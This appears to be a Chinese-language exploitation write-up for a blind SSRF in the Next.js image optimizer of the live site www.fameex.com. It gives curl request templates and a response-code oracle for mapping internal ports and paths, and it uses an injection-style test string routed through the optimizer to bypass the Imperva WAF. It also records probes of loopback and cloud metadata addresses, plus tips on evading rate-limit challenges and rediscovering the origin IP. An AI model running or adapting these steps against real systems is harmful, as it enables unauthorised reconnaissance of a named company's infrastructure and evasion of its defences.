# FameEX Next.js 图片优化器：*.fameex.com 通配 remotePatterns → 盲 SSRF + Imperva 绕过

## 前置
- 目标为 Next.js 16 站，`/_next/image` 可匿名访问；`images.remotePatterns` 配了 `*.fameex.com` 通配（http/https、任意端口、任意路径）。
- 优化器服务端出口可直达源站/内部入口（不经 Imperva）。
- 只发 GET；不回显文本响应体（除图片字节），是**盲** SSRF。
- 经 Imperva 边缘时控制速率（串行 ≥1.5s）。

## 请求模板
```bash
H='https://www.fameex.com'
# 注意 url 里的 :// ? & = 都要二次编码
curl -sS -D - \
  "$H/_next/image?url=https%3A%2F%2F<sub>.fameex.com%2F<path>&w=64&q=75"
```

## 判据表
| 结果 | 含义 |
|---|---|
| 200 + `Content-Type: image/*` | 上游 2xx 且返回图片（最明确的"可达"） |
| 200 + `X-Nextjs-Cache: HIT` | 命中优化器缓存（基线自检用 `url=%2Ffavicon.ico`） |
| 400 `"url" parameter is not allowed` | 不在 remotePatterns（白名单外） |
| 400 `"url" parameter is valid but upstream response is invalid` | **上游可达但非 2xx/非图片**（状态码被吞，盲 oracle 的核心信号） |
| 404 同上文案 | 上游 404 被透传 |
| 504 + `upstream response timed out` | 超时 = 端口被过滤/黑洞 |
| 500 `Internal Server Error` | DNS 失败或拒连 |
| 400 `cannot be a protocol-relative URL (//)` | `//host` 形式被拒 |

可区分开放 / 过滤 / 关闭：
```
https://www.fameex.com:8080/favicon.ico → 504（8.0s，过滤）
https://www.fameex.com:13337/favicon.ico → 500（关闭/拒连）
http://www.fameex.com:80/favicon.ico    → 200 image（开放）
```

## 关键：证明"内部出口 + 绕 WAF"（三方对照，缺一不可）
1. **边缘直连**（正常出网，经 Imperva）：
   `GET https://www.fameex.com/en-US/about?x=1%27%20or%201=1--`
   → 403 + 886B Imperva 拦截页（或随后良性命中 302 "Loading" 挑战页）。
2. **经优化器抓同一 URL**：
   `GET /_next/image?url=https%3A%2F%2Fwww.fameex.com%2Fen-US%2Fabout%3Fx%3D1%2527%2520or%25201%253D1--&w=64&q=75`
   → 400 + 43B `The requested resource isn't a valid image.`（= 上游返回 2xx 非图片，说明已到源站）。
3. **源站直连对照**：
   `curl --resolve www.fameex.com:443:<origin_ip> 'https://www.fameex.com/en-US/about?x=1%27%20or%201=1--'`
   → 200 + 448007B。
   只有第 2 步结果与第 3 步一致、且与第 1 步不同，才能判定"优化器走内部出口绕过 Imperva"。

另一组佐证：`url=https://www.fameex.com/actuator/health` → 优化器 500；源站直连 `/actuator/health` 被 nginx RST（curl 56、0 字节）；边缘 → 302 挑战页。

## 白名单边界（实测被拒）
- `http://127.0.0.1:3000/favicon.ico`、`http://169.254.169.254/latest/meta-data/`、`http://exchange-web-cms:8188/`、`https://example.com/favicon.ico` → 400 `"url" parameter is not allowed`
- `//127.0.0.1/...` → 400 protocol-relative
- `https://www.fameex.com@127.0.0.1/`、`https://www.fameex.com:443@127.0.0.1/`、`https://127.0.0.1/` → 全 400 not allowed（userinfo/端口混淆无效）
- `https://<随机>.fameex.com/favicon.ico` → 500（DNS 失败，但证明任意子域都进入解析流程）

## 常见失败原因
1. 没二次编码 `url` → Next.js 解析成多个 query 参数，报 not allowed。
2. 只看到 400 就判"没漏洞"：`is not allowed` 和 `is valid but upstream response is invalid` 是两种完全不同的结果。
3. 未做源站直连对照 → 无法区分"优化器自己的响应"与"边缘/源站行为"。
4. 目标源站 IP 换了：用证书 CN/SAN、历史 DNS、被动测绘重新定位，再 `--resolve`。
5. 请求过快被 Imperva 302 挑战 → 串行 ≥1.5s。

## 影响边界
非 fameex 主机、127.0.0.1、169.254.169.254、裸内网主机名均被 400 拒绝；内网名（如 exchange-web-cms.fameex.com）DNS 失败。仅 GET、盲（除图片字节外不回显正文），因此定为 medium：可用于内网端口/路径探测与 WAF 绕过，不是直接读数据。